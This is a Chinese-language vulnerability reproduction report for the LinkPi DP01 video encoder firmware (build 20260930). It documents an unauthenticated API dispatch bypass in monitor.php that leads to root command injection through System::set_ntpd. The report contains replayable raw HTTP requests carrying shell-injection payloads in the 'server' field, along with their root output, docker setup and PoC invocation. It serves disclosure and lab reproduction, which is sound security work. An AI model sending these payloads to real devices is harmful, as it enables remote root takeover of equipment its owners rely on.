# VULN-monitor-api-auth-bypass-rce —— LinkPi DP01 20260930 `monitor.php` 未认证 API 派发绕过（省略 `verify`/`login` 参数 → 任意 `Link\Api` 方法 → `System::set_ntpd` root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi DP01（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:70937f115c187b854f37d882c9a1d07892a0ae7eb46e06d30d47be66ad912e18`）
- 组件：Web 根 `/link/webflex/link/monitor.php` + `/link/webflex/link/verify.php`
- 根因：
  - `monitor.php` 直接按 `class`/`func` 参数实例化 `Link\Api\<class>::<func>`；当请求不带 `verify`/`login` 参数时，`link_verify()` 不执行，绕过了同一路由 `/link/<Class>/<func>` 的鉴权。
  - `Link\Api\System::set_ntpd()` 把 `server` 等参数拼入 shell 命令 `exec(...)`，未转义。
- 触发：未认证 `POST /link/monitor.php?class=System&func=set_ntpd`，参数含 `; <cmd> ;`；同一方法经正常路由无凭据时返回 401（对照）。
- 可观察现象（实测）：
  - 对照：`/link/System/set_ntpd` 无凭据 → 401 `认证失败`；`/config/rce.txt` 触发前 404。
  - 触发：`monitor.php` 派发返回 200 `执行完成`；`GET /config/rce.txt` 返回 `uid=0(root)`。
  - 容器内 `/proc/net/tcp` 显示非回环来源 192.168.65.1。
- 证据：`evidence/VULN-monitor-api-auth-bypass-rce.pcap`（90 帧，sha256 `57cd3f8b69133dffe6b0b6a1f523023107b4107afff3c41f27fb7118713e0789`）、`poc/VULN-monitor-api-auth-bypass-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无（`php=true`、`nginx=true`）。触发条件：访问 Web 端口 80；`monitor.php` 在 web root，nginx `location ~\.php$` 可达。
- 同类面（同一根因，未单独当新条目）：`System::set_sys_date()`（`exec("/link/bin/rtc -s time " . $time1 . " '" . $time2 . "'")`，`$time1` 来自 `sysDate`）可经同一 `monitor.php` 绕过调用；其余 `Link\Api\*` 方法（`set_network`、`mountDisk`、`Disk`/`Record`/`Stream` 等）同样因缺 `verify/login` 绕过 `link_verify()`。
- `Link\Api\Local::*` 另有 `REMOTE_ADDR == 127.0.0.1` 限制（本实验室来源 192.168.65.1 会被拒，未绕过）。
- 不覆盖：`set_sys_date` 的独立实测、其他 `Link\Api` 方法逐条影响评估。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-encd1-20260930.zip`（234,664,159 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-encd1-20260930.zip`，
  Last-Modified 2026-10-29 08:31:09 GMT）
  - zip sha256：`c56a6f61845a231247a66911bb3dda841a2690570b7c86c34912fba475089bbb`
  - zip 内除 `rootfs.ext4` 还有 `kernel`（4,645,761 字节）、`u-boot.bin`（512,662）、
    `record.ext4`（104,797,676）、`lcd.bin`/`led.bin`/`logo.bin`/`logo.jpg`/`oled_update.bin`/
    `update.bin`/`update.jpg`/`config`（均未用于本容器）
  - `rootfs.ext4`（Android sparse ext4，462,556,444 字节，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`c15f21ec9f48364d19e054c1e6222543681fb41eb1f99e6da34a16b3c062d425`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`e250dc171652a3f63a237fa9f9226c4d38d30fe8cb08612fc241abeb90a5abe5`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC1V3 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware,netManager}.json`、`link/config/default/{board,config,group,hardware,netManager}.json`、
    `link/config/edid/edid.bin`、`link/config/fac`、`link/script/developer/.git/{index,logs/HEAD}`，
    另多 `link/shell/init/resetGSV6127.sh`（两行写 `/sys/class/gpio/gpio102/value` 的 GPIO 电平脚本）；
    `/link/webflex`（全部 PHP）、`/link/bin`、`/usr/nginx`、`/usr/php`、`/bin/busybox` **逐字节一致**
    （`Monitor` sha256 `fce2a421838ab79d1615a8cffb8945983825fec7db376dd871825697d783e7a3`、
    `NetManager` `5bb9f864c4892cf26bef3a009df2c72e6cdb046dd046953faa2a79f92c909a54`、
    `nginx` `07fcb15fee0e53fe461365d83c4f174a5c5daa6b3be8e232f799988300169c99`、
    `php-fpm` `b1f36ba34be0c9ba760af048c05e4d059fe732a46d4056e76a4758ea78f445fc`、
    `busybox` `79d3b22d0beeb40cbb2b5dc6a59b49b3c2ae014f4df1a7d0b8c0dd6b04d19224`）
    → Web 层 20 条既有 VULN 根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-dp01:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:70937f115c187b854f37d882c9a1d07892a0ae7eb46e06d30d47be66ad912e18`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1V3 20260930 的差异**（迁移对照用）：
  1. 芯片相同（SS524V100 / ARM32 EABI5），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同（DP01 = 型号 `ENCD1`）：`board.json` 的 `interfaceV.DP` 为 `GSV6127`（mipi，protocols `DP`，
     dstFramerate 60），`interfaceA` 为 `DP`（IT6801，2 声道，did 1）+ `HDMI-OUT` + `Line-In`/`Line-Out`（ES8388）；
     `hardware.json` 的 `model`/`fac` 为 `ENCD1`、输入为 `DP`、`extraVo=VGA`、`maxInput/maxOutput=4K30`、
     `gpio.name=gpio2_4` / `gpio.mux=bspmm 0x102F0050 0x1200` / `gpio.index=20`（`gpio.type` 仍为 `sysfs`）；
     `config.json` 有 10 条通道（`DP`(vi, enabled) / `USBCam` / `Net1`..`Net4` / `File` / `ColorKey` / `Image` / `Mix`）；
     `group.json` 的 `type` 为 `ENCD1`；`netManager.json` 的 `gw` 为 `eth1`（ENC4S 为 `eth0`）；有 `/link/config/led`
     （16 灯矩阵配置，与 ENC1V3 同）；
  3. BusyBox 同为 **v1.31.1**（ENC1 为 1.20.2）——`tar` 拒绝符号链接成员；
  4. `/link/bin/Monitor` 与 ENC1V3/ENC4S 同构建（sha256 相同，`RPC::initRPC` 只注册 `remote` 对象，
     `JsonRPCServer::call` 的空指针解引用路径仍在，见 `VULN-jsonrpc-null-deref-dos`）；
  5. 其余 daemon 集合与 ENC1V3 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_dp01_20260930 linkpi-dp01:20260930
PORT=$(docker port linkpi_dp01_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-monitor-api-auth-bypass-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-monitor-api-auth-bypass-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/rce.txt` | 404 | 153 |
| 30 | `POST /link/System/set_ntpd` | 401 |  |
| 44 | `POST /link/monitor.php?class=System&func=set_ntpd` | 200 |  |
| 57 | `GET /config/rce.txt` | 200 | 39 |
| 71 | `POST /link/monitor.php?class=System&func=set_ntpd` | 200 |  |
| 83 | `GET /config/rce_src.txt` | 200 | 3000 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c4f8820b12c36a11d73b83da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=fbb4217fe8b47f273c036e14539b8f98; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/rce.txt` → 404

```http
GET /config/rce.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c4f8820b12c36a11d73b83da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：对照：正常受保护路由 `POST /link/System/set_ntpd` → 401（需要 Digest/会话）

```http
POST /link/System/set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 30
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c4f8820b12c36a11d73b83da
Connection: close

{"server": "x", "sync": false}
```

**关键响应**：

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Set-Cookie: PHPSESSID=45e4d6b90fe256108e033893befdbbc0; path=/

{
    "data": "",
    "status": "error",
    "msg": "认证失败"
}
```

### 第 4 步：触发：未认证 `POST /link/monitor.php?class=System&func=set_ntpd`，`server` 注入到 `exec()` → 200 `success`

```http
POST /link/monitor.php?class=System&func=set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c4f8820b12c36a11d73b83da
Connection: close

{"server": "127.0.0.1; id > /link/config/rce.txt; #", "sync": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=590cb7b1b64e3aec94adb868aa7e6b30; path=/

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 5 步：读回：`GET /config/rce.txt` → `uid=0(root)`

```http
GET /config/rce.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c4f8820b12c36a11d73b83da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 6 步：来源：同一入口再写 `/proc/net/tcp` 到 `rce_src.txt`

```http
POST /link/monitor.php?class=System&func=set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 86
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c4f8820b12c36a11d73b83da
Connection: close

{"server": "127.0.0.1; cat /proc/net/tcp > /link/config/rce_src.txt; #", "sync": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=7f48838c863f0122135b4331fe892cd6; path=/

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 7 步：读回：`GET /config/rce_src.txt`

```http
GET /config/rce_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c4f8820b12c36a11d73b83da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   8: 0100007F:B01C 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        0 454168923 2 000000006c818800 20 0 0 10 -1
  11: 0100007F:2328 0100007F:B01C 01 00000000:00000008 00:00000000 00000000     0        0…
```

## 5. 判定依据（证据）

- `evidence/VULN-monitor-api-auth-bypass-rce.pcap`：**90 帧**；sha256 `57cd3f8b69133dffe6b0b6a1f523023107b4107afff3c41f27fb7118713e0789`
- nonce：`RV-c4f8820b12c36a11d73b83da`（MANIFEST 同名；PCAP 原始字节出现 **7** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57681`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/rce.txt is 404 before trigger: HTTP 404` |
| PASS | `control: intended route /link/System/set_ntpd without credentials is rejected: HTTP 401 body[:80]='{\n    "data": "",\n    "status": "error",\n    "msg": "认证失败"\n}'` |
| PASS | `trigger: POST /link/monitor.php?class=System&func=set_ntpd accepted unauthenticated: HTTP 200 body[:120]='{\n    "data": "",\n    "status": "success",\n    "msg": "执行完成"\n}'` |
| PASS | `readback: GET /config/rce.txt shows command output as root: HTTP 200 body='uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: request arrives from non-loopback client (container /proc/net/tcp): HTTP 200/200 established on :80 -> [('172.17.0.23', 80, '192.168.65.1', 46283)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 API 方法的逐条整理。
- `Local` 类的 127.0.0.1 限制绕过。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-monitor-api-auth-bypass-rce.md`
